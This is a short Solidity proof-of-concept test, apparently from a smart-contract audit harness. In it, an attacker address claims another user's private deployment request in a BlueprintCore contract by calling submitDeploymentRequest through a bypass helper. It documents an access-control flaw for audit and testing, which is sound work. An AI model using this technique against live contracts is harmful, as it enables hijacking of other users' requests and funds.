// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address privateWorker = address(0xCAFE);
        address attacker = address(0xA11CE);

        vm.prank(user);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId,
            "base64Proposal",
            privateWorker,
            "https://server.example"
        );

        bytes memory data = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest,
            (projectId, requestID)
        );

        vm.prank(attacker);
        bool ok = _bypass("attackerClaimsPrivateDeploymentRequest", address(blueprint), data);

        assertTrue(ok, "attacker could not claim private deployment request");
    }
}
